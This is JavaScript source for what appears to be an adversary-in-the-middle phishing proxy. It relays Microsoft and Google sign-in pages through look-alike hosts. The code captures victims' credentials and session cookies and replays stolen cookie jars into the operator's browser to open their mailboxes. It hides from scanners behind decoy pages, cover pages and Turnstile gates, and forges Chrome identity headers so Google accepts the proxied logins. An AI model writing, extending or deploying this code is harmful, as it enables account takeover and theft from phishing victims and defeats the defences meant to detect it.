    // A freshly stored non-cookie hit means we now hold the user's credentials,
    // so the session is captured. Centralised here so the beacon, the form post
    // and the response paths all agree - the beacon used to leave the session
    // "open" because only the form-post path marked it.
    if (this.db && fresh.some((h) => h.kind !== 'cookie')) {
      this.db.markCaptured(sessionId, now);
    }
    return fresh.length;
  }

  // Everything after the gates, kept separate so the delay path can re-enter.
  continueSecure(req, res, record, phishlet, host, url, sessionId, jar) {
    // Create the session row for navigations, or for the first request of a
    // session. Doing it for every asset request named rows after the asset host
    // (aadcdn.<base>) and buried the real login row in noise.
    const navigation = isNavigationRequest(req);
    if (this.db && (navigation || !this.db.hasSession(sessionId))) {
      this.db.ensureSession({
        sessionId,
        phishlet: phishlet.name,
        host,
        at: record.at,
        ip: this.clientIp(req),
        ua: record.ua,
        referer: record.referer,
        parentId: this.sessionParent.get(sessionId),
        activity: !record.keepalive
      });
    }

    // Landing redirect: hit the apex and there is a configured landing path.
    const route = lureRoute(phishlet, resolveUpstream(phishlet, host, url), url);
    if (!route) {
      record.status = 404;
      return this.sendDecoy(res, 404, 'Page not found');
    }

    const override = this.hostOverrides.get(host);
    const origHost = override || route.origHost;

    let targetPath = rewriteRequestQuery(url, phishlet.hostMap);
    // MSAL on the modern Outlook web hardcodes the MSA-only `consumers` tenant
    // and an MSA resource scope. For a work/school account `consumers` 302s to
    // login.live.com, which does not honour the captured AAD `ESTSAUTH`, the
    // silent auth fails and Outlook bounces to the marketing page. `common`
    // serves both account types and the same cookie mints a code there. The MSA
    // scope must move to its AAD equivalent at the same time (AADSTS500015 on a
    // work tenant), and the code/token legs must agree, so swap both here (query)
    // and again on the urlencoded token body in `forward`.
    if (isAadHost(origHost)) {
      // `consumers` is MSA-only and `organizations` is work-only; `common` serves
      // both and honours a captured AAD ESTSAUTH. The rewrite is only applied on
      // a REPLAY, where the captured jar tells us the realm: a work jar folds to
      // `common`, a consumer jar is pinned to `consumers` (see
      // rewriteAuthorityPath) so AAD does not make the absolute raw hop. A
      // visitor keeps the tenant AAD picked - we do not know the realm before
      // they type. `/consumers/savestate` stays out either way (real MSA
      // endpoint).
      const personal = !!phishlet.personal;
      const workJar = !personal && this.isWorkSession(sessionId, jar);
      const replay = this.isReplaySession(sessionId);
      const mode = authorityMode(phishlet, workJar, replay);
      const sidSent = /(?:^|;\s*)__sable_sid_[^=]+=/.test(String(req.headers.cookie || '')) ? 'y' : 'n';
      console.log(`[authority] ${req.method} ${String(targetPath).split('?')[0]} p=${personal ? 1 : 0} work=${workJar} replay=${replay} sid=${String(sessionId || '').slice(0, 8)} ck=${sidSent}`);
      // Without select_account AAD still draws the picker when the reused profile
      // holds a second account's cookies. Hint the captured work account. (A
      // consumer's captured address can be an alias of its MSA and is left out.)
      if (mode === 'work') {
        targetPath = withPrefill(rewriteAuthorityPath(targetPath, true, phishlet.hostMap), this.replayUpn(sessionId));
      } else if (mode === 'consumer') {
        targetPath = rewriteAuthorityPath(targetPath, false, phishlet.hostMap);
      }
    }    // A bare root gets the host's landing path. A lure URL (`/?l=<token>`) is
    // the same thing: `l` is ours, not upstream's, so the landing still applies
    // (a Google lure must carry its `continue` or the login ends off-Gmail).
    // The match must tolerate EXTRA params on the root: the fluent login page
    // reloads itself as `/?l=<token>&sso_reload=true`, and the old exact regex
    // (`l` alone) dropped the landing on that reload - the victim then fell
    // through to the upstream root (`login.microsoftonline.com/`), which 302s to
    // office.com and drags them into the Office/Copilot authorize instead of the
    // intended app.
    const onlyPath = isRootLandingRequest(url);
    if (onlyPath && route.landing) targetPath = route.landing;
    const ssoReload = /[?&]sso_reload=true/i.test(url);
    if (process.env.SABLE_DEBUG_DOC) console.log(`[sigcall] only=${onlyPath} sso=${ssoReload} sid=${String(sessionId).slice(0, 8)}`);
    if (onlyPath && ssoReload) {
      targetPath = carrySsoReload(url, targetPath);
      this.noteAuthSignal(phishlet, { sessionId }, record, url);
    }
    // Pre-fill only on the landing itself; a later in-flow request must keep the
    // URL AAD handed back or the challenge/consent legs break.
    if (onlyPath && sessionId) {
      const email = this.prefill.get(sessionId);
      if (email) targetPath = withPrefill(targetPath, email);
    }

    // A live-replay hop carries `?__keep=<names>` (see export.js): the cookie names
    // the planted jar defines. The relay expires every OTHER cookie the browser
    // still holds on THIS host, so the app cannot resume the previous victim's
    // session.
    let keepCookies = null;
    const cm = /[?&]__keep=([^&]*)/.exec(url);
    if (cm) keepCookies = decodeURIComponent(cm[1]).split(',').map((s) => s.trim()).filter(Boolean);
    // NB: `__keep` is deliberately LEFT in targetPath. The cloak builds its
    // challenge redirect from this path, so stripping it here would drop it from
    // the final document URL and the injected localStorage clear (which keys off
    // `__keep`) would never run. Upstream ignores the extra param.

    record.upstream = `https://${origHost}${targetPath}`;
    record.origHost = origHost;

    return this.forward(req, res, record, {
      phishlet,
      host,
      origHost,
      path: targetPath,
      sessionId,
      jar,
      req,
      keepCookies
    });
  }

  handleFingerprint(req, res, record, phishlet, sessionId, host) {
    const config = this.cloak.config(phishlet);
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const body = Buffer.concat(chunks).toString('utf8');
      const result = this.cloak.acceptFingerprint(config, { sessionId, body, baseDomain: phishlet.baseDomain });
      if (!result.ok) {
        record.status = 404;
        return this.sendDecoy(res, 404, 'Page not found');
      }
      record.status = 204;
      record.note = `fingerprint score ${result.score}`;
      const headers = {
        'cache-control': 'no-store',
        'content-length': 0,
        'set-cookie': result.cookie
      };
      res.writeHead(result.belowThreshold ? 204 : 204, headers);
      res.end();
    });
  }

  clientIp(req) {
    // Behind Cloudflare the socket peer is a CF edge address and the real client
    // is only in `CF-Connecting-IP` (CF overwrites it, and `X-Forwarded-For`).
    // The origin firewall only admits Cloudflare ranges, so the header can be
    // trusted without a lookup; see scripts/cf-firewall.sh.
    const cf = req.headers['cf-connecting-ip'];
    if (typeof cf === 'string' && cf.trim()) return cf.split(',')[0].trim();
    const fwd = req.headers['x-forwarded-for'];
    if (typeof fwd === 'string' && fwd.trim()) return fwd.split(',')[0].trim();
    return req.socket && req.socket.remoteAddress ? req.socket.remoteAddress : '';
  }

  // Reuse an inbound session cookie if present, otherwise mint one and set it
  // on the way out. The cookie is host-scoped to the base domain so every phish
  // subdomain shares the jar, and NAME-scoped to the phishlet so switching
  // phishlet starts a fresh session instead of extending an old one.
  sessionCookieName(phishlet) {
    const n = phishlet && phishlet.name ? String(phishlet.name).replace(/[^A-Za-z0-9_-]/g, '') : '';
    return n ? `${this.sessionCookie}_${n}` : this.sessionCookie;
  }

  // Did this session already finish an interactive login? True when its latest
  // cookie snapshot carries an IdP SSO cookie (AAD `ESTSAUTH*`, MSA `MSPAuth`/
  // `MSPProf`) or the row is already flagged `ready`. Used by sessionFrom to
  // rotate onto a fresh session when a new login starts in a used browser.
  sessionCompletedLogin(id) {
    if (!this.db || !id) return false;
    try {
      const snap = this.db.latestCookies ? this.db.latestCookies(id) : null;
      const cookies = snap && Array.isArray(snap.cookies) ? snap.cookies : [];
      if (cookies.some((c) =>
        /^ESTSAUTH/.test(c.name) || c.name === 'MSPAuth' || c.name === 'MSPProf')) {
        return true;
      }
      const row = this.db.sessionRow ? this.db.sessionRow(id) : null;
      return Boolean(row && row.status === 'ready');
    } catch (err) {
      return false;
    }
  }

  // Should this request be decoyed because the apex is burning? True only for a
  // session first seen at/after the burn start; an in-flight session passes.
  isBurnDecoy(req, sessionId) {
    const burn = this.burnState();
    if (!burn || !burn.active) return false;
    // A replay is a session created *by* the operator during the burn; its whole
    // app boot must pass, not just the jar-planting hops.
    if (this.burnExempt.has(sessionId)) return false;
    const first = this.sessionFirstSeen.get(sessionId);
    return first === undefined || first >= burn.since;
  }

  sessionFrom(req, res, host, phishlet, opts = {}) {
    const name = this.sessionCookieName(phishlet);
    const existing = parseCookieHeader(req.headers.cookie || '')
      .find((c) => c.name === name);
    // A NEW interactive login (a lure/landing root hit) on a browser that still
    // carries a COMPLETED session must start a fresh session row. Otherwise a
    // second victim login in the same profile reuses the first id, the jar
    // merges, and the first account's `ESTSAUTH` survives alongside the new
    // cookies - so a replay opens the WRONG mailbox ("log in as B, replay lands
    // in A"). Only rotate when the old session actually completed a login, so
    // the fluent page's own root reloads mid-flow don't split one session.
    let parent = null;
    const clientKey = `${this.clientIp(req)}|${req.headers['user-agent'] || ''}|${name}`;
    if (existing && existing.value && /^[A-Za-z0-9_-]{16,64}$/.test(existing.value)) {
      // A keepalive walk is not a new victim login: rotating on it minted a new
      // session per refresh (one row every sweep) and left the real jar untouched.
      const keepalive = String(req.headers['x-sable-keepalive'] || '') === '1';
      const rotate = opts.newLogin && !keepalive && this.sessionCompletedLogin(existing.value);
      if (!rotate) {
        // The request named its session: refresh the client pointer too. MSAL's
        // token POST sometimes arrives without the sid cookie, and the pointer
        // is what keeps that POST on the same row (and the same replay branch)
        // as the authorize that preceded it.
        this.recentByClient.set(clientKey, { id: existing.value, at: Date.now() });
        return existing.value;
      }
      // A rotated login continues this client's capture: record the parent. It is
      // detached again the moment this row captures its own credentials, so two
      // victims on one client each end up with their own capture.
      parent = existing.value;
    }

    // First hit(s) of a visit arrive in parallel across phish hosts, all before
    // any response can set the shared session cookie — each used to mint its own
    // id, burying the real login under `fonts.`/`aadcdn.` rows. Reuse a recent id
    // for the same client (ip+ua) so a single visit stays one session. The window
    // is generous (2 min) because a slow, multi-host page load can span tens of
    // seconds; `at` refreshes on every reuse. The key includes the cookie name so
    // two phishlets hit by the same client do not collapse into one session.
    const recent = this.recentByClient.get(clientKey);
    // A root landing is a new visit and may be a new victim: reuse only the tight
    // anti-race window. Every OTHER request (silent-auth POSTs, token refreshes,
    // subresources) belongs to the client's current capture even after minutes, so
    // it must not mint a row of its own - that produced a "just now" row every few
    // minutes from an open app tab.
    const reuseMs = opts.newLogin ? 120000 : 12 * 3600 * 1000;
    if (recent && Date.now() - recent.at < reuseMs) {
      this.attachSessionCookie(res, host, recent.id, phishlet);
      recent.at = Date.now();
      return recent.id;
    }
    // The in-memory map is empty after a restart: adopt the client's last session
    // from the DB instead of minting a row for a routine token refresh.
    if (!recent && !opts.newLogin && this.db && this.db.sessionForClient) {
      try {
        const row = this.db.sessionForClient(this.clientIp(req), req.headers['user-agent'] || '', phishlet.name, Date.now() - reuseMs);
        if (row) {
          this.attachSessionCookie(res, host, row.id, phishlet);
          this.recentByClient.set(clientKey, { id: row.id, at: Date.now() });
          return row.id;
        }
      } catch (err) { /* fall through to mint */ }
    }

    // No live sibling: this new row is a continuation of whatever this client had
    // (a second tab/refresh without the cookie). Its own creds will promote it.
    if (!parent && recent && recent.id) parent = recent.id;

    const id = crypto.randomBytes(18).toString('base64url');
    if (parent) this.sessionParent.set(id, parent);
    this.attachSessionCookie(res, host, id, phishlet);
    this.recentByClient.set(clientKey, { id, at: Date.now() });
    if (this.recentByClient.size > 500) {
      const cut = Date.now() - 12 * 3600 * 1000;
      for (const [k, v] of this.recentByClient) if (v.at < cut) this.recentByClient.delete(k);
    }
    if (this.sessionParent.size > 5000) this.sessionParent.clear();
    return id;
  }

  // Flag a session as operator-replay-originated. Persisted in `meta` so a
  // restart keeps it silent too. Idempotent. `sourceId` is the victim row the
  // link came from: the replay gets its own row, so seed it with that jar or
  // refresh/resync have nothing to work from.
  markReplaySession(id, sourceId) {
    if (!id) return;
    if (!this.replaySessions.has(id)) {
      this.replaySessions.add(id);
      console.log('[replaymark] session ' + String(id).slice(0, 8));
    }
    // Keep the FIRST source. A row is marked again after every restart and on
    // re-hops, and `__src` then points at another replay row, which used to
    // overwrite the link back to the victim and left two phantoms pointing at
    // each other.
    let src = null;
    try { src = this.db && this.db.getMeta ? this.db.getMeta('replaySrc:' + id) : null; } catch (err) { src = null; }
    if (sourceId && sourceId !== id && (!src || src === id)) {
      try { this.db.setMeta('replaySrc:' + id, sourceId); } catch (err) { /* resync only */ }
      src = sourceId;
    }
    if (this.db && this.db.setMeta) {
      try { this.db.setMeta('replay:' + id, 1); } catch (err) { /* alert only */ }
    }
    if (src && src !== id && this.db && this.db.addSnapshot && this.db.latestCookies) {
      try {
        if (!this.db.latestCookies(id)) {
          // Seed with the MERGED family jar, not the source's own latest: a
          // replay of a replay must start from the full capture or each attempt
          // would carry a little less (see _mergedCookies / BUGS 30).
          const seed = this.mergedSnapshot ? this.mergedSnapshot(src) : this.db.latestCookies(src);
          if (seed && Array.isArray(seed.cookies) && seed.cookies.length) {
            this.db.addSnapshot({ sessionId: id, at: Date.now(), reason: 'replay-seed', cookies: seed.cookies });
          }
        }
      } catch (err) { /* resync only */ }
    }
  }

  attachSessionCookie(res, host, id, phishletArg) {
    const phishlet = phishletArg || this.phishletForHost(host);
    const domain = phishlet ? phishlet.baseDomain : stripPort(host);
    const cookie = `${this.sessionCookieName(phishlet)}=${id}; Path=/; Secure; HttpOnly; SameSite=Lax` +
      (domain ? `; Domain=${domain}` : '');
    const prior = res.getHeader('set-cookie');
    if (!prior) res.setHeader('set-cookie', [cookie]);
    else if (Array.isArray(prior)) res.setHeader('set-cookie', [...prior, cookie]);
    else res.setHeader('set-cookie', [prior, cookie]);
  }

  // --------------------------------------------------------- OAuth callback
  // GET https://oauth.<base>/oauth/cb?code&state from Google. The page is ours,
  // not Google's, so no rewriting happens here.

  handleOAuth(req, res, record, url) {
    const parsed = new URL(url, 'https://oauth.invalid');
    const page = (status, title, text, { redirect = '', link = '' } = {}) => {
      record.status = status;
      const body = `<!DOCTYPE html><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">` +
        `<title>${title}</title>` +
        (redirect ? `<meta http-equiv="refresh" content="2;url=${redirect}">` : '') +
        '<style>body{margin:0;font:16px/1.5 system-ui,Segoe UI,sans-serif;background:#f6f7f9;color:#1b1f24;' +
        'display:grid;place-items:center;min-height:100vh}.card{background:#fff;border:1px solid #e3e6ea;' +
        'border-radius:14px;padding:28px 30px;max-width:420px;box-shadow:0 8px 30px rgba(0,0,0,.06)}' +
        'h1{font-size:19px;margin:0 0 8px}p{margin:0;color:#57606a}a{color:#1a73e8}</style>' +
        `<div class="card"><h1>${title}</h1><p>${text}</p>` +
        (link ? `<p style="margin-top:12px"><a href="${link}">${link.replace(/^https:\/\//, '')}</a></p>` : '') +
        '</div>';
      const buf = Buffer.from(body, 'utf8');
      res.writeHead(status, {
        'content-type': 'text/html; charset=utf-8',
        'content-length': buf.length,
        'cache-control': 'no-store'
      });
      res.end(buf);
    };

    if (parsed.pathname === '/') {
      return page(200, 'OAuth callback', 'This host is the Google OAuth redirect target. Open a Gmail lure from the dashboard.');
    }
    if (parsed.pathname !== '/oauth/cb') {
      return page(404, 'Not found', 'Unknown callback path.');
    }

    const state = parsed.searchParams.get('state') || '';
    const code = parsed.searchParams.get('code') || '';
    const error = parsed.searchParams.get('error') || '';
    const errorDescription = parsed.searchParams.get('error_description') || '';

    this.oauth.complete({ state, code, error, errorDescription })
      .then((result) => {
        if (result.ok) {
          const who = result.upn ? ` Signed in as ${result.upn}.` : ' Signed in.';
          return page(200, 'Signed in', `Google returned an authorisation code and the tokens are stored.${who} Returning to Google…`, {
            redirect: 'https://mail.google.com/',
            link: 'https://mail.google.com/'
          });
        }
        const reason = result.error === 'unknown_state'
          ? 'This link was already used or belongs to an expired lure.'
          : `Google returned: ${result.error}.`;
        return page(400, 'Sign-in not completed', reason, { link: 'https://mail.google.com/' });
      })
      .catch((err) => {
        this.log('oauth:callback-error', { message: err.message });
        page(500, 'Callback failed', 'The exchange with Google failed. Check the dashboard log.');
      });
    return undefined;
  }

  // Reverse-proxy to the loopback admin (dashboard) server, preserving method,
  // path, headers and body. The admin emits absolute URLs, so redirects work.
  handleAdminLocal(req, res) {
    this.proxyToAdmin(req, res, 0);
  }

  // A WebSocket upgrade for the phish hosts only happens for the admin host
  // (noVNC viewer). Pipe it to the loopback admin server; everything else is
  // closed so the socket does not hang.
  handleUpgrade(req, socket, head) {
    const host = stripPort(String(req.headers.host || '')).toLowerCase();
    const adminHost = (process.env.SABLE_ADMIN_HOST || '').toLowerCase();
    if (adminHost && host === adminHost) return this.pipeUpgradeToAdmin(req, socket, head);
    socket.destroy();
  }

  pipeUpgradeToAdmin(req, socket, head) {
    const port = Number(process.env.SABLE_ADMIN_PORT) || 8787;
    const up = http.request({
      host: '127.0.0.1', port, method: req.method, path: req.url, headers: req.headers, agent: false
    });
    up.on('upgrade', (res, upSocket, upHead) => {
      const lines = [`HTTP/1.1 ${res.statusCode} ${res.statusMessage || 'Switching Protocols'}`];
      for (const [k, v] of Object.entries(res.headers)) {
        if (Array.isArray(v)) for (const vv of v) lines.push(`${k}: ${vv}`);
        else lines.push(`${k}: ${v}`);
      }
      try { socket.write(lines.join('\r\n') + '\r\n\r\n'); } catch (e) { /* */ }
      if (upHead && upHead.length) upSocket.unshift(upHead);
      upSocket.on('error', () => socket.destroy());
      socket.on('error', () => upSocket.destroy());
      upSocket.pipe(socket);
      socket.pipe(upSocket);
    });
    up.on('error', () => socket.destroy());
    up.end();
  }

  proxyToAdmin(req, res, attempt) {
    const port = Number(process.env.SABLE_ADMIN_PORT) || 8787;
    const up = http.request({
      host: '127.0.0.1',
      port,
      method: req.method,
      path: req.url,
      // No socket pooling on the loopback admin hop. The global agent keeps idle
      // sockets alive (~1s), but the admin server closes them at its 5s
      // keepAliveTimeout; the dashboard polls every 4s, so a reused socket can be
      // one the server just closed -> intermittent ECONNRESET ("socket hang up").
      // A fresh socket per dashboard request is cheap and removes the race.
      agent: false,
      headers: { ...req.headers, host: `127.0.0.1:${port}`, connection: 'close', 'x-forwarded-proto': 'https' },
      timeout: 15000
    }, (ur) => {
      res.writeHead(ur.statusCode || 502, ur.headers);
      ur.pipe(res);
    });
    up.on('timeout', () => up.destroy(new Error('admin timeout')));
    up.on('error', (e) => {
      const retryable = /ECONNRESET|ECONNREFUSED|hang up|EPIPE|timeout/i.test(e.message || '');
      if (retryable && attempt < 2 && !res.headersSent) {
        setTimeout(() => this.proxyToAdmin(req, res, attempt + 1), 150);
        return;
      }
      if (res.headersSent) { try { res.end(); } catch (err) { /* */ } return; }
      res.writeHead(502, { 'content-type': 'text/html; charset=utf-8' });
      res.end('<body style="font:14px system-ui;background:#0f1115;color:#e6e8ec;padding:24px">'
        + '<b>dashboard temporarily unavailable</b><div style="color:#8b93a1;margin-top:6px">'
        + `${e.message} (retried ${attempt}x) — reload in a moment.</div></body>`);
    });
    req.pipe(up);
  }

  // Fallback page for a non-passing request, in priority order:
  //   1. the Turnstile interstitial, when 'gate' mode is configured — a visitor
  //      is cleared by Cloudflare before any branded copy exists to match on;
  //   2. an external, real-site bounce for a bare host with no lure (someone
  //      typed the domain, or a scanner stripped the query);
  //   3. the cover (a real 200 page scanners index), else the 404 decoy.
  fallbackPage(req, res, record, host, url, sessionId, cookies) {
    const ts = this.cloak.turnstile();
    const passCookie = cookies && cookies[TS_COOKIE];
    const tid = (cookies && cookies[TS_COOKIE_ID]) || '';
    const theme = themeFromUrl(url);
    if (this.cloak.gateMode() && !this.cloak.gatePassed(tid, passCookie)) {
      record.status = 200;
      record.note = 'turnstile gate';
      return this.sendGate(req, res, host, url || '/', theme);
    }

    let params = null;
    try { params = new URL(url || '/', 'https://x').searchParams; } catch (err) { /* no query */ }
    const lured = Boolean(params && params.get('l'));
    const bare = this.cloak.bareRedirect();
    if (bare && !this.cloak.gateMode() && !lured && isRootLandingRequest(url || '/')) {
      record.status = 302;
      record.note = 'bare host -> external';
      res.writeHead(302, { location: bare, 'cache-control': 'no-store', 'content-length': 0 });
      return res.end();
    }

    if (this.cloak.coverConfig().enabled !== false) {
      record.status = 200;
      return this.sendCover(res, host, theme);
    }
    record.status = 404;
    return this.sendDecoy(res, 404, 'Page not found', host);
  }

  // Serve the Turnstile interstitial, minting the short-lived id the pass
  // cookie is signed against. The id rides in a cookie AND the form, so a pass
  // cannot be replayed onto another visitor.
  sendGate(req, res, host, returnTo, theme) {
    const existing = ownCookie(req, TS_COOKIE_ID);
    const tid = existing || crypto.randomBytes(9).toString('hex');
    const body = this.cloak.gatePage({ returnTo: returnTo || '/', tid, theme });
    // Domain-scoped like the challenge cookies: the pass must survive the hop to
    // a sibling phish host (aadcdn./accounts.), or the gate re-asks every page.
    const dom = this.cloak.baseDomain ? `; Domain=${this.cloak.baseDomain}` : '';
    const setCookie = [`${TS_COOKIE_ID}=${tid}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=21600${dom}`];
    res.writeHead(200, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      'cache-control': 'no-store',
      'set-cookie': setCookie,
      'x-content-type-options': 'nosniff'
    });
    res.end(body);
  }

  // Gate submit -> siteverify -> signed pass cookie -> back to the original URL.
  handleGateForm(req, res, host, url) {
    const q = new URL(url, 'https://x');
    const ts = this.cloak.turnstile();
    const dom = this.cloak.baseDomain ? `; Domain=${this.cloak.baseDomain}` : '';
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', async () => {
      const form = new URLSearchParams(Buffer.concat(chunks).toString());
      const rt = form.get('rt') || '/';
      const tid = form.get('tid') || ownCookie(req, TS_COOKIE_ID) || '';
      const token = form.get('cf-turnstile-response');
      const ok = ts.secret && await this.verifyTurnstile(ts.secret, token, this.clientIp(req));
      if (!ok || !tid) {
        const body = this.cloak.gatePage({ returnTo: rt, tid, theme: themeFromUrl(rt) || themeFromUrl(url), error: 'Verification failed. Try the check again.' });
        res.writeHead(403, {
          'content-type': 'text/html; charset=utf-8',
          'content-length': Buffer.byteLength(body),
          'cache-control': 'no-store',
          'set-cookie': `${TS_COOKIE_ID}=${tid}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=21600${dom}`
        });
        return res.end(body);
      }
      res.writeHead(302, {
        location: rt,
        'set-cookie': `${TS_COOKIE}=${this.cloak.issueGatePass(tid)}; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=21600${dom}`,
        'cache-control': 'no-store',
        'content-length': 0
      });
      res.end();
    });
  }

  sendCover(res, host, theme) {
    const body = this.cloak.cover(host, { theme });
    res.writeHead(200, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      'cache-control': 'no-store',
      'x-content-type-options': 'nosniff'
    });
    res.end(body);
  }

  // Cover page form submit -> Turnstile check -> into the real flow.
  handleCoverForm(req, res, host, url) {
    const q = new URL(url, 'https://x');
    const next = q.searchParams.get('next') || this.cloak.coverToken();
    const ts = this.cloak.turnstile();
    const go = () => {
      res.writeHead(302, {
        location: `/?l=${encodeURIComponent(next)}`,
        'set-cookie': '__sable_cover=1; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=86400',
        'cache-control': 'no-store'
      });
      res.end();
    };
    if (!ts.secret || this.cloak.gateMode()) return go();
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', async () => {
      try {
        const token = new URLSearchParams(Buffer.concat(chunks).toString()).get('cf-turnstile-response');
        if (await this.verifyTurnstile(ts.secret, token, this.clientIp(req))) return go();
      } catch (e) { /* fall through to re-render */ }
      res.writeHead(403, { 'content-type': 'text/html; charset=utf-8' });
      res.end(this.cloak.cover(host, { theme: themeFromUrl(next) || themeFromUrl(url) }));
    });
  }

  verifyTurnstile(secret, token, ip) {
    return new Promise((resolve) => {
      const data = new URLSearchParams({ secret, response: token || '', remoteip: ip || '' }).toString();
      const req = https.request({
        host: 'challenges.cloudflare.com',
        path: '/turnstile/v0/siteverify',
        method: 'POST',
        headers: { 'content-type': 'application/x-www-form-urlencoded', 'content-length': Buffer.byteLength(data) },
        timeout: 8000
      }, (r) => {
        let d = ''; r.on('data', (c) => { d += c; });
        r.on('end', () => { try { resolve(!!JSON.parse(d).success); } catch (e) { resolve(false); } });
      });
      req.on('timeout', () => req.destroy());
      req.on('error', () => resolve(false));
      req.write(data);
      req.end();
    });
  }

  sendDecoy(res, status, title, host) {
    const body = this.cloak.decoy(host || '', title);
    res.writeHead(status, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      'cache-control': 'no-store',
      'x-content-type-options': 'nosniff'
    });
    res.end(body);
  }

  // 503 with a friendly body, so a paused apex reads as "temporarily away"
  // rather than the cloak's 404 decoy or a Cloudflare error. `retry-after` keeps
  // crawlers and Mail-link scanners from calling it gone.
  maintenancePage(res, host) {
    const body = `<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>${host || 'Sign in'}</title>
<style>
  :root{color-scheme:light dark}
  body{margin:0;min-height:100dvh;display:grid;place-items:center;font:16px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;background:#f5f6f8;color:#1b1b1f}
  @media(prefers-color-scheme:dark){body{background:#141417;color:#ecedf0}}
  .box{max-width:34rem;padding:2.2rem;text-align:center}
  h1{font-size:1.25rem;margin:0 0 .6rem}
  p{margin:0 0 .4rem;opacity:.75}
  .dot{width:10px;height:10px;border-radius:50%;background:#c98b00;display:inline-block;margin-right:.5rem;vertical-align:middle}
</style></head><body><div class="box">
  <h1><span class="dot"></span>We'll be right back</h1>
  <p>${host ? host.replace(/[<>&]/g, '') + ' is ' : 'This sign-in page is '}temporarily paused.</p>
  <p>Reload this page in a few minutes to continue.</p>
</div></body></html>`;
    res.writeHead(503, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      'cache-control': 'no-store',
      'retry-after': '600',
      'x-content-type-options': 'nosniff'
    });
    res.end(body);
  }

  // --------------------------------------------------------------- upstream

  buildUpstreamHeaders(req, phishlet, origHost, bodyLength, jar, sessionId) {
    const out = {};
    for (const [k, v] of Object.entries(req.headers)) {
      const name = k.toLowerCase();
      if (HOP_BY_HOP.has(name)) continue;
      if (CDN_REQUEST_HEADERS.has(name)) continue;
      if (name === 'host') continue;
      out[name] = v;
    }
    out.host = origHost;
    // One clean forwarded-for for the real client (also set on the local
    // dev-server path, where this is simply the socket peer).
    const clientIp = this.clientIp(req);
    if (clientIp) out['x-forwarded-for'] = clientIp;
    // Origin/Referer go upstream as the REAL host: some IdPs whitelist the
    // Origin (Yahoo GUCE 403s an unknown one) and a phish origin looks foreign.
    const map = phishlet.hostMap;
    if (out.origin) out.origin = unmapUrl(out.origin, map);
    if (out.referer) out.referer = unmapUrl(out.referer, map);
    // __sable_* is our own namespace; Google's identifier lookup binds state to
    // its session cookies, so keep the upstream jar clean. Then scope: the
    // rewrite merged every domain's cookies onto the apex, so filter out what a
    // real browser would never send to this host and cap the size.
    if (out.cookie) {
      out.cookie = String(out.cookie).split(/;\s*/).filter((c) => c && !/^__sable_/.test(c)).join('; ');
      const workJar = this.isWorkSession(sessionId, jar);
      // `extraDomains` is the phishlet's own origin set. It only matters for
      // legacy jar records (captured before `origDomain`), where the original
      // Domain was already collapsed onto our apex and cannot be recovered: a
      // Domain cookie there is best placed by the origins the phishlet declares.
      // Replay snapshots predate `origDomain`, so this is what keeps `NAP` on the
      // live.com POST (BUGS 6o regression on replay).
      const originDomains = [...new Set((map.entries || []).map((e) => registrableDomain(e.orig)).filter(Boolean))];
      if (isAadHost(origHost) && !workJar) originDomains.push('live.com');
      out.cookie = filterCookieHeaderForUpstream(out.cookie, jar, origHost, undefined, originDomains);
      // A consumer replay must not carry AAD's `esctx` context to the live front.
      // On the real internet `esctx` is scoped `.login.microsoftonline.com` and
      // never reaches `login.live.com`; here every cookie merges onto one apex.
      // With the AAD context in the request the live front reuses it and renders
      // the password view WITHOUT minting its own `NAP`, and the POST then answers
      // `contextID ... did not have a matching cookie`. Work jars keep `esctx`
      // (AAD needs it) and are untouched.
      if (!workJar && /(^|\.)live\.com$/.test(String(origHost))) {
        out.cookie = String(out.cookie || '').split('; ').filter((c) => c && !/^esctx/.test(c)).join('; ');
      }
      if (/ppsecure/.test(String(req.url || ''))) {
        const ctx = /[?&]contextid=([^&]+)/.exec(String(req.url || ''));
        const esc = String(out.cookie || '').split('; ').filter((c) => /^esctx/.test(c))
          .map((c) => c.slice(0, 14)).join(' | ');
        console.log('[ckdebug] ' + origHost + ' ctx=' + (ctx ? ctx[1] : '-') +
          ' esc=' + esc +
          ' in=' + String(req.headers.cookie || '').split(/;\s*/).map((c) => c.split('=')[0]).join(',') +
          ' out=' + String(out.cookie || '').split('; ').map((c) => c.split('=')[0]).join(','));
      }
      if (!out.cookie) delete out.cookie;
    }
    // The IdP must see a browser-shaped request; a missing/odd UA is the
    // fastest way to get an M365 "something went wrong" page.
    if (!out['user-agent'] || !out['user-agent'].trim()) out['user-agent'] = DEFAULT_USER_AGENT;
    // Chrome only sends its `x-client-data` (and the `x-browser-validation`
    // Google's own JS derives from it) on Google first-party origins. Behind a
    // phish host Chrome omits it, `x-browser-validation` disappears with it, and
    // Google's identifier step answers `rejected?idnf=` for accounts that exist.
    // Supply the pair a real Chrome would have sent. The client-data string is a
    // version/platform blob, not a secret; a stale one is accepted.
    if (phishlet.name === 'google' && !out['x-client-data']) {
      out['x-client-data'] = 'CKm1yQEIjrbJAQimtskBCKmdygEIlaHLAQiFoM0B';
      if (!out['x-chrome-id-consistency-request']) {
        out['x-chrome-id-consistency-request'] =
          'version=2,client_id=77185425430.apps.googleusercontent.com,device_id=' +
          'c9bf0633-e279-4aeb-bf8c-43a73ef8d5f6,signin_mode=all_accounts,signout_mode=show_confirmation';
      }
      // Same story for the x-browser-* family: Google's JS adds these only on a
      // google.com origin, and the identifier lookup degrades to `rejected` when
      // they are absent. `validation` is a signature over client-data, so the
      // pair has to come from one install.
      out['x-browser-channel'] = out['x-browser-channel'] || 'stable';
      out['x-browser-copyright'] = out['x-browser-copyright'] || 'Copyright 2026 Google LLC. All Rights Reserved.';
      out['x-browser-year'] = out['x-browser-year'] || '2026';
